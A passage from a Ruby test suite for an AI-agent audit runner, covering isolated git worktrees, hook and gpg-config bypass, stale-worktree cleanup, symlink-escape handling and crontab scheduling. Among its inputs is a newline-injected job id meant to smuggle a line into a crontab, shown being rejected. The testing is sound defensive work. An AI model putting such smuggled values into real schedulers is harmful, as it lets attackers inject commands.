    _out, err, st = Open3.capture3("git", "config", "core.fsmonitor", fsmonitor, chdir: @repo_dir)
    assert_predicate st, :success?, err

    manager = AuditManager::WorktreeManager.new(@config)
    result = manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "inert-commit-job",
                                            timestamp_tag: "20261222-140000") do |wt|
      File.write(File.join(wt[:path], "inert.txt"), "inert\n")
    end

    assert_equal ["inert.txt"], result["changed_files"]
    refute_path_exists File.join(marker_dir, "prepare-commit-msg")
    refute_path_exists File.join(marker_dir, "post-commit")
    refute_path_exists File.join(marker_dir, "fsmonitor")
  end

  def test_worktree_finalize_commits_untracked_files_despite_status_config
    _out, err, st = Open3.capture3("git", "config", "status.showUntrackedFiles", "no", chdir: @repo_dir)
    assert_predicate st, :success?, err

    manager = AuditManager::WorktreeManager.new(@config)
    result = manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "untracked-job",
                                            timestamp_tag: "20261222-170000") do |wt|
      File.write(File.join(wt[:path], "agent_new.txt"), "new\n")
    end

    assert_equal ["agent_new.txt"], result["changed_files"]
    files_out, _err, files_st = Open3.capture3("git", "ls-tree", "-r", "--name-only", result["branch"], chdir: @repo_dir)
    assert_predicate files_st, :success?
    assert_includes files_out.lines.map(&:strip), "agent_new.txt"
  end

  def test_worktree_cleanup_failure_does_not_mask_original_error
    wm = AuditManager::WorktreeManager.new(@config)
    cleanup_boom = ->(*) { raise "cleanup exploded" }
    wm.stub(:cleanup_worktree!, cleanup_boom) do
      # An in-flight exception preserves the worktree, so cleanup is skipped
      # and cannot mask the agent's error.
      worktree_path = nil
      _out, err_log = capture_io do
        err = assert_raises(RuntimeError) do
          wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "cleanup-guard-job",
                                    timestamp_tag: "20261222-150000") do |wt|
            worktree_path = wt[:path]
            File.write(File.join(wt[:path], "agent_work.txt"), "keep\n")
            raise "agent exploded"
          end
        end
        assert_equal "agent exploded", err.message
      end
      assert_empty err_log
      assert_path_exists File.join(worktree_path, "agent_work.txt")
    end

    # On normal completion cleanup runs; a sanitizer failure must not mask it.
    sanitizer_boom = ->(_message) { raise "sanitizer exploded" }
    AuditManager::LogSanitizer.stub(:sanitize_message, sanitizer_boom) do
      wm.stub(:cleanup_worktree!, cleanup_boom) do
        _out2, err_log2 = capture_io do
          err2 = assert_raises(RuntimeError) do
            wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "cleanup-guard-two",
                                      timestamp_tag: "20261222-160000") { |_wt| nil }
          end
          assert_equal "cleanup exploded", err2.message
        end
        assert_includes err_log2, "worktree cleanup failed"
      end
    end
  end

  def test_worktree_preserves_changes_on_any_exception_or_interrupt
    [StandardError, Interrupt, SystemExit].each_with_index do |error_class, idx|
      worktree_path = nil
      branch = nil
      err = assert_raises(error_class) do
        AuditManager::WorktreeManager.new(@config).with_isolated_worktree(
          repo_dir: @repo_dir, job_id: "preserve-#{idx}-job", timestamp_tag: "20261223-120000"
        ) do |wt|
          worktree_path = wt[:path]
          branch = wt[:branch]
          File.write(File.join(wt[:path], "agent_work.txt"), "do not delete\n")
          raise error_class, "agent interrupted"
        end
      end
      assert_equal "agent interrupted", err.message
      assert_path_exists File.join(worktree_path, "agent_work.txt")
      assert_path_exists File.join(@config.worktree_meta_dir, "#{File.basename(worktree_path)}.json")
      branches, _br_err, br_st = Open3.capture3("git", "branch", "--list", branch, chdir: @repo_dir)
      assert_predicate br_st, :success?
      assert_includes branches, branch
    end
  end

  def test_worktree_creation_failure_rolls_back_partial_worktree_after_hook
    wm = AuditManager::WorktreeManager.new(@config)
    original_capture = AuditManager::ProcessRunner.method(:capture)
    hook_failure = lambda do |*args, **kwargs|
      res = original_capture.call(*args, **kwargs)
      if args[0] == "git" && args.include?("worktree") && args.include?("add")
        # Simulate a failing post-checkout hook: git already created the
        # worktree directory, branch and admin entry before returning failure.
        [res[0], "post-checkout hook failed\n", AuditManager::ProcessRunner::ResultStatus.new(1)]
      else
        res
      end
    end

    err = nil
    _out, err_log = capture_io do
      AuditManager::ProcessRunner.stub(:capture, hook_failure) do
        err = assert_raises(AuditManager::ValidationError) do
          wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "hook-rollback-job",
                                    timestamp_tag: "20261223-130000") { |_wt| flunk "block must not run" }
        end
      end
    end
    assert_includes err.message, "post-checkout hook failed"
    assert_empty err_log, "rollback must not emit warnings when cleanup succeeds"
    assert_empty Dir.children(@config.worktrees_dir), "partial worktree directory must be removed"
    assert_empty Dir.children(@config.worktree_meta_dir)
    branches, _br_err, br_st = Open3.capture3("git", "branch", "--list", "klim/hook-rollback-job/*", chdir: @repo_dir)
    assert_predicate br_st, :success?
    assert_empty branches.strip, "partial branch must be deleted"
    worktrees, _wt_err, wt_st = Open3.capture3("git", "worktree", "list", chdir: @repo_dir)
    assert_predicate wt_st, :success?
    assert_equal 1, worktrees.lines.size, "worktree admin entry must be pruned"
  end

  def test_worktree_creation_failure_keeps_reused_branch_and_rolls_back_directory
    manager = AuditManager::WorktreeManager.new(@config)
    first = manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "reuse-rollback-job",
                                           timestamp_tag: "20261223-140000") do |wt|
      File.write(File.join(wt[:path], "keep.txt"), "keep\n")
    end
    branch = first["branch"]

    original_capture = AuditManager::ProcessRunner.method(:capture)
    hook_failure = lambda do |*args, **kwargs|
      res = original_capture.call(*args, **kwargs)
      if args[0] == "git" && args.include?("worktree") && args.include?("add")
        [res[0], "post-checkout hook failed\n", AuditManager::ProcessRunner::ResultStatus.new(1)]
      else
        res
      end
    end

    _out, err_log = capture_io do
      AuditManager::ProcessRunner.stub(:capture, hook_failure) do
        err = assert_raises(AuditManager::ValidationError) do
          manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "reuse-rollback-job",
                                         timestamp_tag: "20261223-140000", continue_branch: branch) { |_wt| flunk "block must not run" }
        end
        assert_includes err.message, "post-checkout hook failed"
      end
    end
    assert_empty err_log
    assert_empty Dir.children(@config.worktrees_dir)
    assert_empty Dir.children(@config.worktree_meta_dir)
    branches, _br_err, br_st = Open3.capture3("git", "branch", "--list", branch, chdir: @repo_dir)
    assert_predicate br_st, :success?
    assert_includes branches, branch, "reused branch must never be deleted on rollback"
    worktrees, _wt_err, wt_st = Open3.capture3("git", "worktree", "list", chdir: @repo_dir)
    assert_predicate wt_st, :success?
    assert_equal 1, worktrees.lines.size
  end

  def test_process_runner_timeout_with_detached_descendant_returns_promptly
    skip "setsid not available" unless system("command -v setsid >/dev/null 2>&1")

    started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
    # setsid child inherits the stdout pipe and keeps it open after the
    # parent is killed, so .value on the reader thread would block forever.
    res = AuditManager::ProcessRunner.run(
      ["bash", "-c", "setsid sh -c 'sleep 30' & wait"],
      chdir: @repo_dir, timeout_sec: 1
    )
    elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
    assert_equal "timeout", res[:status]
    assert_operator elapsed, :<, 8, "timeout must not wait for detached descendants (took #{elapsed.round(1)}s)"
  end

  def test_runner_invalid_hand_edited_timeout_falls_back_to_default
    begin
      JSON.parse(File.read(@config.jobs_file))
    rescue StandardError
      []
    end
    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "bad-timeout-job", "name" => "Bad Timeout", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 30 },
               inline_script: "#!/usr/bin/env bash\necho quick\n", creating: true)
    records = JSON.parse(File.read(@config.jobs_file))
    records.each { |r| r["timeout_sec"] = 0 if r["id"] == "bad-timeout-job" }
    File.write(@config.jobs_file, JSON.pretty_generate(records))

    rec = AuditManager::Runner.new(config: @config).run_job("bad-timeout-job")
    assert_equal "ok", rec["status"]
  end

  def test_runner_sanitize_timeout_sec_preserves_fractional_values
    runner = AuditManager::Runner.new(config: @config)
    assert_in_delta(0.5, runner.send(:sanitize_timeout_sec, 0.5))
    assert_in_delta(30.0, runner.send(:sanitize_timeout_sec, "30.0"))
    assert_in_delta(86_400.0, runner.send(:sanitize_timeout_sec, "86400"))

    fallback = AuditManager::Config::DEFAULT_TIMEOUT_SEC
    ["abc", 0, -5, "NaN", "Infinity", "90000"].each do |raw|
      assert_equal fallback, runner.send(:sanitize_timeout_sec, raw)
    end
  end

  def test_worktree_write_with_symlinked_data_dir
    link_dir = File.join(@tmp_dir, "data-link")
    File.symlink(@data_dir, link_dir)
    linked_config = AuditManager::Config.new(data_dir: link_dir)

    store = AuditManager::JobStore.new(linked_config)
    store.save({ "id" => "symlink-wt-job", "name" => "Symlink WT", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho changed > wt_file.txt\n", creating: true)

    rec = AuditManager::Runner.new(config: linked_config).run_job("symlink-wt-job")
    assert_equal "ok", rec["status"], rec.inspect
    assert_equal false, File.exist?(File.join(@repo_dir, "wt_file.txt"))
  end

  def test_worktree_commit_bypasses_target_repo_pre_commit_hooks
    hook = File.join(@repo_dir, ".git", "hooks", "pre-commit")
    File.write(hook, "#!/usr/bin/env bash\necho rejected >&2\nexit 1\n")
    File.chmod(0o755, hook)

    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "hook-job", "name" => "Hook Job", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho changed > hook_file.txt\n", creating: true)

    rec = AuditManager::Runner.new(config: @config).run_job("hook-job")
    assert_equal "ok", rec["status"], rec.inspect
    assert_equal 0, rec["exit_code"]
    assert_empty Dir.children(@config.worktrees_dir)
    assert_empty Dir.children(@config.worktree_meta_dir)
  end

  def test_worktree_finalize_failure_preserves_full_git_output_in_err_log
    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "finalize-fail-job", "name" => "Finalize Fail", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho changed > fail_file.txt\n", creating: true)

    long_stdout = (1..40).map { |i| format("HOOK_STDOUT_LINE_%02d_%s", i, "x" * 40) }.join("\n") + "\n"
    long_stderr = (1..40).map { |i| format("HOOK_STDERR_LINE_%02d_%s", i, "y" * 40) }.join("\n") + "\n"
    original_capture = AuditManager::ProcessRunner.method(:capture)
    commit_capture = lambda do |*args, **kwargs|
      if args[0] == "git" && args.include?("commit")
        [long_stdout, long_stderr, AuditManager::ProcessRunner::ResultStatus.new(1)]
      else
        original_capture.call(*args, **kwargs)
      end
    end

    rec = AuditManager::ProcessRunner.stub(:capture, commit_capture) do
      AuditManager::Runner.new(config: @config).run_job("finalize-fail-job")
    end
    assert_equal "error", rec["status"]
    assert_includes File.read(rec["report_file"]), "git commit"

    err_log = rec["report_file"].sub(/\.md\z/, ".err.log")
    assert File.file?(err_log), "expected .err.log for failed finalize commit"
    err_text = File.read(err_log)
    assert_includes err_text, "HOOK_STDOUT_LINE_01"
    assert_includes err_text, "HOOK_STDOUT_LINE_40"
    assert_includes err_text, "HOOK_STDERR_LINE_01"
    assert_includes err_text, "HOOK_STDERR_LINE_40"
    assert_operator err_text.bytesize, :>, long_stdout.bytesize + long_stderr.bytesize

    branches, _err, st = Open3.capture3("git", "branch", "--list", "klim/finalize-fail-job/*", chdir: @repo_dir)
    assert_predicate st, :success?
    refute_empty branches.strip, "failed commit must preserve the klim branch instead of deleting it"
    refute_empty Dir.children(@config.worktrees_dir), "failed commit must preserve the worktree"
    assert_equal 1, Dir.children(@config.worktree_meta_dir).size, "manifest must remain for preserved worktree"
  end

  def test_worktree_directory_path_stays_short_and_metadata_tracks_job
    long_job_id = "j" * 64
    captured = nil
    manifest = nil
    result = AuditManager::WorktreeManager.new(@config).with_isolated_worktree(
      repo_dir: @repo_dir, job_id: long_job_id, timestamp_tag: "20261222-120000"
    ) do |wt|
      captured = wt
      manifest_path = File.join(@config.worktree_meta_dir, "#{File.basename(wt[:path])}.json")
      manifest = JSON.parse(File.read(manifest_path))
      File.write(File.join(wt[:path], "note.txt"), "hello\n")
    end

    assert_match(/\A[0-9a-f]{12}\z/, File.basename(captured[:path]))
    assert_match(%r{\Aklim/#{long_job_id}/20261222-120000-[0-9a-f]{4}\z}, result["branch"])
    assert_equal long_job_id, manifest["job_id"]
    assert_equal result["branch"], manifest["branch"]
    assert_equal @repo_dir, manifest["repo_dir"]
    assert_equal "20261222-120000", manifest["timestamp_tag"]
    assert_equal captured[:path], manifest["worktree_dir"]
    assert_empty Dir.children(@config.worktree_meta_dir)
    assert_empty Dir.children(@config.worktrees_dir)
  end

  def test_gc_removes_stale_worktrees_and_preserves_active_locked_runs
    original_capture = AuditManager::ProcessRunner.method(:capture)
    failing_commit = lambda do |*args, **kwargs|
      if args[0] == "git" && args.include?("commit")
        ["", "simulated hook failure\n", AuditManager::ProcessRunner::ResultStatus.new(1)]
      else
        original_capture.call(*args, **kwargs)
      end
    end

    manager = AuditManager::WorktreeManager.new(@config)
    AuditManager::ProcessRunner.stub(:capture, failing_commit) do
      assert_raises(AuditManager::WorktreeFinalizeError) do
        manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "gc-stale-job", timestamp_tag: "20261222-120000") do |wt|
          File.write(File.join(wt[:path], "stale.txt"), "changed\n")
        end
      end
    end
    assert_equal 1, Dir.children(@config.worktrees_dir).size
    stale_name = Dir.children(@config.worktrees_dir).first
    stale_branch = JSON.parse(File.read(File.join(@config.worktree_meta_dir, "#{stale_name}.json")))["branch"]

    File.open(File.join(@config.locks_dir, "gc-active-job.lock"), File::RDWR | File::CREAT, 0o600) do |active_lock|
      assert active_lock.flock(File::LOCK_EX | File::LOCK_NB)
      AuditManager::ProcessRunner.stub(:capture, failing_commit) do
        assert_raises(AuditManager::WorktreeFinalizeError) do
          manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "gc-active-job", timestamp_tag: "20261222-130000") do |wt|
            File.write(File.join(wt[:path], "active.txt"), "changed\n")
          end
        end
      end
      active_name = Dir.children(@config.worktrees_dir).find { |n| n != stale_name }
      refute_nil active_name, "expected a worktree for the active locked job"

      code, out, err = run_cli(["gc", "--dry-run", "--json"])
      assert_equal 0, code, err
      preview = JSON.parse(out)
      assert_equal true, preview["dry_run"]
      assert_equal([stale_name], preview["removed"].map { |i| i["name"] })
      assert_equal([active_name], preview["skipped_active"].map { |i| i["name"] })
      assert Dir.exist?(File.join(@config.worktrees_dir, stale_name))

      code, out, err = run_cli(["gc", "--json"])
      assert_equal 0, code, err
      summary = JSON.parse(out)
      assert_equal([stale_name], summary["removed"].map { |i| i["name"] })
      assert_equal([active_name], summary["skipped_active"].map { |i| i["name"] })
      refute Dir.exist?(File.join(@config.worktrees_dir, stale_name))
      refute_path_exists File.join(@config.worktree_meta_dir, "#{stale_name}.json")
      assert Dir.exist?(File.join(@config.worktrees_dir, active_name))
      assert_path_exists File.join(@config.worktree_meta_dir, "#{active_name}.json")
    end

    branches, _err, st = Open3.capture3("git", "branch", "--list", stale_branch, chdir: @repo_dir)
    assert_predicate st, :success?
    refute_empty branches.strip, "GC must preserve the klim branch with agent changes"
  end

  def test_gc_skips_unsafe_and_unknown_worktree_entries
    outside = File.join(@tmp_dir, "outside-target")
    FileUtils.mkdir_p(outside)
    FileUtils.touch(File.join(outside, "keep.txt"))
    File.symlink(outside, File.join(@config.worktrees_dir, "escape-link"))
    FileUtils.mkdir_p(File.join(@config.worktrees_dir, "legacy-unknown"))

    code, out, err = run_cli(["gc", "--json"])
    assert_equal 0, code, err
    summary = JSON.parse(out)
    assert_equal ["escape-link"], summary["skipped_unsafe"]
    assert_equal ["legacy-unknown"], summary["skipped_unknown"]
    assert_path_exists File.join(outside, "keep.txt")
    assert Dir.exist?(File.join(@config.worktrees_dir, "legacy-unknown"))
  end

  def test_gc_preserves_manifest_and_reports_failure_when_removal_fails
    name = "failstale0001"
    entry = File.join(@config.worktrees_dir, name)
    FileUtils.mkdir_p(entry)
    File.write(File.join(entry, "change.txt"), "uncommitted\n")
    manifest_path = write_worktree_manifest(name, job_id: "gc-fail-job", repo_dir: @repo_dir)

    noop_rm_rf = ->(_path) {}
    FileUtils.stub(:rm_rf, noop_rm_rf) do
      code, out, err = run_cli(["gc"])
      assert_equal 1, code, err
      assert_includes out, "Failed to remove stale worktree #{name}"
      assert_includes out, "failed=1"
    end

    assert Dir.exist?(entry)
    assert_path_exists manifest_path

    FileUtils.stub(:rm_rf, noop_rm_rf) do
      code, out, err = run_cli(["gc", "--json"])
      assert_equal 1, code, err
      summary = JSON.parse(out)
      assert_equal [{ "name" => name, "job_id" => "gc-fail-job" }], summary["failed"]
      assert_empty summary["removed"]
      assert_empty summary["pruned_repos"]
    end
  end

  def test_gc_removes_orphan_manifests_only_when_worktree_dir_is_gone
    name = "orphan0001"
    manifest_path = write_worktree_manifest(name, job_id: "orphan-job", repo_dir: @repo_dir)
    non_json = File.join(@config.worktree_meta_dir, "notes.txt")
    File.write(non_json, "keep\n")
    outside = File.join(@tmp_dir, "outside.json")
    File.write(outside, "{}")
    symlink_manifest = File.join(@config.worktree_meta_dir, "linked.json")
    File.symlink(outside, symlink_manifest)

    code, out, err = run_cli(["gc", "--dry-run", "--json"])
    assert_equal 0, code, err
    preview = JSON.parse(out)
    assert_equal [name], preview["removed_manifests"]
    assert_path_exists manifest_path

    code, out, err = run_cli(["gc", "--json"])
    assert_equal 0, code, err
    summary = JSON.parse(out)
    assert_equal [name], summary["removed_manifests"]
    refute_path_exists manifest_path
    assert_path_exists non_json
    assert_path_exists outside
    assert File.symlink?(symlink_manifest)
  end

  def test_gc_removes_stale_worktree_created_through_symlinked_data_dir
    link_dir = File.join(@tmp_dir, "data-link")
    File.symlink(@data_dir, link_dir)
    linked_config = AuditManager::Config.new(data_dir: link_dir)

    original_capture = AuditManager::ProcessRunner.method(:capture)
    failing_commit = lambda do |*args, **kwargs|
      if args[0] == "git" && args.include?("commit")
        ["", "simulated hook failure\n", AuditManager::ProcessRunner::ResultStatus.new(1)]
      else
        original_capture.call(*args, **kwargs)
      end
    end

    AuditManager::ProcessRunner.stub(:capture, failing_commit) do
      assert_raises(AuditManager::WorktreeFinalizeError) do
        AuditManager::WorktreeManager.new(linked_config).with_isolated_worktree(
          repo_dir: @repo_dir, job_id: "gc-symlink-job", timestamp_tag: "20261222-120000"
        ) { |wt| File.write(File.join(wt[:path], "symlinked.txt"), "changed\n") }
      end
    end

    name = Dir.children(@config.worktrees_dir).first
    refute_nil name, "expected preserved worktree from symlinked data dir"
    code, out, err = run_cli(["gc", "--json"])
    assert_equal 0, code, err
    summary = JSON.parse(out)
    assert_equal([name], summary["removed"].map { |item| item["name"] })
    refute Dir.exist?(File.join(@config.worktrees_dir, name))
    refute_path_exists File.join(@config.worktree_meta_dir, "#{name}.json")
  end

  def test_gc_does_not_report_pruned_repo_when_repo_dir_missing
    name = "missingrepo0001"
    entry = File.join(@config.worktrees_dir, name)
    FileUtils.mkdir_p(entry)
    manifest_path = write_worktree_manifest(name, job_id: "gc-missing-repo-job", repo_dir: File.join(@tmp_dir, "gone-repo"))

    code, out, err = run_cli(["gc", "--json"])
    assert_equal 0, code, err
    summary = JSON.parse(out)
    assert_equal([name], summary["removed"].map { |item| item["name"] })
    assert_empty summary["pruned_repos"]
    refute Dir.exist?(entry)
    refute_path_exists manifest_path
  end

  def test_worktree_write_fails_fast_on_core_bare_repository
    _out, err, st = Open3.capture3("git", "config", "--local", "core.bare", "true", chdir: @repo_dir)
    assert_predicate st, :success?, err

    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "bare-job", "name" => "Bare Job", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho changed > bare_file.txt\n", creating: true)

    rec = AuditManager::Runner.new(config: @config).run_job("bare-job")
    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "core.bare=true"
    assert_includes report, "git config --local core.bare false"
    assert_empty Dir.children(@config.worktrees_dir)
  end

  def test_worktree_write_rejects_genuine_bare_repository_without_modifying_config
    bare_dir = File.join(@tmp_dir, "bare.git")
    _out, err, st = Open3.capture3("git", "init", "--bare", bare_dir)
    assert_predicate st, :success?, err

    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "genuine-bare-job", "name" => "Genuine Bare", "enabled" => true,
                 "repo_dir" => bare_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho changed > bare_file.txt\n", creating: true)

    config_before = File.read(File.join(bare_dir, "config"))
    rec = AuditManager::Runner.new(config: @config).run_job("genuine-bare-job")
    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "bare Git repository"
    assert_includes report, "repo_dir"
    assert_includes report, "working tree"
    refute_includes report, "git config --local core.bare false"
    assert_equal config_before, File.read(File.join(bare_dir, "config"))
  end

  def test_worktree_commit_ignores_repository_gpg_signing_config
    signer = File.join(@tmp_dir, "broken-gpg.sh")
    File.write(signer, "#!/bin/sh\necho 'gpg failed to sign the data' >&2\nexit 1\n")
    File.chmod(0o755, signer)
    _out, err, st = Open3.capture3("git", "config", "gpg.program", signer, chdir: @repo_dir)
    assert_predicate st, :success?, err
    _out, err, st = Open3.capture3("git", "config", "commit.gpgsign", "true", chdir: @repo_dir)
    assert_predicate st, :success?, err

    manager = AuditManager::WorktreeManager.new(@config)
    result = manager.with_isolated_worktree(repo_dir: @repo_dir, job_id: "gpg-job", timestamp_tag: "20261221-190000") do |wt|
      File.write(File.join(wt[:path], "signed_anyway.txt"), "committed\n")
    end

    assert_match(%r{\Aklim/gpg-job/20261221-190000-[0-9a-f]{4}\z}, result["branch"])
    assert_equal ["signed_anyway.txt"], result["changed_files"]

    files_out, err, st = Open3.capture3("git", "ls-tree", "-r", "--name-only", result["branch"], chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_includes files_out, "signed_anyway.txt"
    refute_path_exists File.join(@repo_dir, "signed_anyway.txt")
    assert_empty Dir.children(@config.worktrees_dir)
  end

  def test_runner_missing_git_worktree_records_error_history
    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "nogit-job", "name" => "NoGit", "enabled" => true,
                 "repo_dir" => @repo_dir, "source_type" => "inline", "timeout_sec" => 60,
                 "workspace_mode" => "worktree_write" },
               inline_script: "#!/usr/bin/env bash\necho hi\n", creating: true)

    empty_bin = File.join(@tmp_dir, "empty-bin")
    FileUtils.mkdir_p(empty_bin)
    prev_path = ENV["PATH"]
    begin
      ENV["PATH"] = empty_bin
      rec = AuditManager::Runner.new(config: @config).run_job("nogit-job")
    ensure
      ENV["PATH"] = prev_path
    end
    assert_equal "error", rec["status"]
    refute_nil rec["report_file"]
    assert(AuditManager::HistoryStore.new(@config).all.any? { |r| r["job_id"] == "nogit-job" && r["status"] == "error" })
  end

  def test_default_runner_script_quoted_args_and_chain_suffix
    skip "default_agent_runner.sh bash-stub test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-agent")
    File.write(fake_bin, "#!/usr/bin/env bash\nprintf 'ARG<%s>\\n' \"$@\"\n")
    File.chmod(0o755, fake_bin)

    env = {
      "AUDIT_AGENT_TYPE" => "custom", "AUDIT_AGENT_BIN" => fake_bin,
      "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_PROMPT" => "base prompt",
      "AUDIT_AGENT_ARGS" => '--add-dir "/path with space"',
      "KLIM_CHAIN_PROMPT_SUFFIX" => "CHAIN-SUFFIX-MARKER"
    }
    out, err, st = Open3.capture3(env, "bash", File.join(@config.root_dir, "bin", "default_agent_runner.sh"), chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_includes out, "ARG</path with space>"
    assert_includes out, "CHAIN-SUFFIX-MARKER"
  end

  def test_sample_script_leading_dash_prompt_and_dir_flags
    skip "sample_file_audit.sh bash-stub test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-codex")
    File.write(fake_bin, "#!/usr/bin/env bash\nprintf 'ARG<%s>\\n' \"$@\"\n")
    File.chmod(0o755, fake_bin)

    env = {
      "AUDIT_AGENT_TYPE" => "codex", "AUDIT_AGENT_BIN" => fake_bin,
      "AUDIT_REPO_DIR" => @repo_dir, "AUDIT_PROMPT" => "-leading-dash prompt"
    }
    out, err, st = Open3.capture3(env, "bash", File.join(@config.root_dir, "examples", "sample_file_audit.sh"), chdir: @repo_dir)
    assert_predicate st, :success?, err
    assert_includes out, "ARG<-->"
    assert_includes out, "ARG<-C>"
    assert_includes out, "-leading-dash prompt"
  end

  def test_strict_inline_chain_with_default_runner_template
    skip "default_agent_runner.sh inline chain test requires POSIX" if AuditManager::Platform.windows?
    fake_bin = File.join(@tmp_dir, "fake-chain-agent")
    File.write(fake_bin, <<~BASH)
      #!/usr/bin/env bash
      printf '%s\\n' "$@"
      printf '\\n```json klim-handoff\\n{"continue": true, "severity": "info", "summary": "ok", "next_focus": [], "data": {}}\\n```\\n'
    BASH
    File.chmod(0o755, fake_bin)

    template = File.read(File.join(@config.root_dir, "bin", "default_agent_runner.sh"))
    store = AuditManager::JobStore.new(@config)
    %w[chain-step-one chain-step-two].each do |id|
      store.save({ "id" => id, "name" => id, "enabled" => true, "repo_dir" => @repo_dir,
                   "source_type" => "inline", "agent_type" => "custom", "agent_bin" => fake_bin,
                   "audit_prompt" => "do the thing", "timeout_sec" => 60 },
                 inline_script: template, creating: true)
    end
    AuditManager::ChainStore.new(@config).save({
                                                 "id" => "strict-template-chain", "name" => "Strict Template",
                                                 "steps" => %w[chain-step-one chain-step-two], "enabled" => true, "handoff_mode" => "strict"
                                               }, creating: true)

    manifest = AuditManager::ChainRunner.new(config: @config).run_chain("strict-template-chain")
    assert_equal "ok", manifest["status"], manifest.inspect
    assert(manifest["steps"].all? { |s| s["handoff_valid"] })
  end

  def test_scheduler_rejects_invalid_ids_and_control_chars_on_all_backends
    create_sample_job("sample-local-audit")
    jobs = JSON.parse(File.read(@config.jobs_file))
    jobs << { "id" => "bad\nid", "name" => "Evil", "enabled" => true,
              "cron_expr" => "0 2 * * *", "source_type" => "prompt", "agent_type" => "agy" }
    File.write(@config.jobs_file, JSON.generate(jobs))

    linux = AuditManager::Scheduler.new(@config, os: :linux).preview
    assert_includes linux[:stdout], "sample-local-audit"
    refute_includes linux[:stdout], "bad\nid"
    assert_includes linux[:stderr], "invalid id"

    win = AuditManager::Scheduler.new(@config, os: :windows)
    err = assert_raises(AuditManager::ValidationError) do
      win.build_schtasks_create_args({ "id" => "bad\nid", "cron_expr" => "0 2 * * *" }, :job)
    end
    assert_includes err.message, "invalid"

    mac = AuditManager::Scheduler.new(@config, os: :macos)
    assert_nil mac.send(:launchd_plist_path, { "id" => "bad\nid" }, :job)
  end

  def test_scheduler_crontab_read_failure_aborts_and_unbalanced_markers_are_rejected
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    scheduler.stub(:read_user_crontab, { ok: false, content: "", error: "permission denied" }) do
      result = scheduler.install!
      assert_equal false, result[:ok]
      assert_includes result[:stderr], "permission denied"
    end
    scheduler.stub(:write_user_crontab, ->(_) { flunk "must not write crontab on read failure" }) do
      scheduler.stub(:read_user_crontab, { ok: false, content: "", error: "denied" }) { scheduler.remove! }
    end

    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, "# BEGIN KLIM MANAGED BLOCK\n0 2 * * * keep-me\n")
    end
    assert_includes err.message, "unbalanced"

    # Equal marker counts but wrong order used to discard the line after the
    # BEGIN marker; the stack check must reject the whole file before any
    # line is dropped.
    out_of_order = "# END KLIM MANAGED BLOCK\nMAILTO=me\n" \
                   "# BEGIN KLIM MANAGED BLOCK\n0 3 * * * /important/job\n"
    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, out_of_order)
    end
    assert_includes err.message, "out of order"

    err = assert_raises(AuditManager::ValidationError) do
      scheduler.send(:strip_managed_block, "# BEGIN KLIM MANAGED BLOCK\n# END KLIM MANAGED BLOCK\n# END KLIM MANAGED BLOCK\n")
    end
    assert_includes err.message, "out of order"

    balanced = "MAILTO=me\n# BEGIN KLIM MANAGED BLOCK\n0 3 * * * managed\n# END KLIM MANAGED BLOCK\nKEEP=1\n"
    assert_equal "MAILTO=me\nKEEP=1\n", scheduler.send(:strip_managed_block, balanced)
  end

  def test_strip_managed_block_with_nested_markers_drops_all_managed_lines
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    text = "KEEP=1\n" \
           "# BEGIN KLIM MANAGED BLOCK\n" \
           "0 1 * * * outer-managed\n" \
           "# BEGIN KLIM MANAGED BLOCK\n" \
           "0 2 * * * inner-managed\n" \
           "# END KLIM MANAGED BLOCK\n" \
           "0 3 * * * still-inner\n" \
           "# END KLIM MANAGED BLOCK\n" \
           "KEEP=2\n"
    assert_equal "KEEP=1\nKEEP=2\n", scheduler.send(:strip_managed_block, text)
  end

  def test_scheduler_linux_crontab_updates_hold_shared_lock
    create_sample_job("sample-local-audit")
    scheduler = AuditManager::Scheduler.new(@config, os: :linux)
    lock_path = scheduler.send(:linux_crontab_lock_path)

    lock_held = lambda do
      File.open(lock_path, File::RDWR | File::CREAT, 0o600) do |file|
        !file.flock(File::LOCK_EX | File::LOCK_NB)
      end
    end
    observed = []
    written = []
    read = lambda do
      observed << [:read, lock_held.call]
      { ok: true, content: "# keep-me\n" }
    end
    write = lambda do |content|
      observed << [:write, lock_held.call]
      written << content
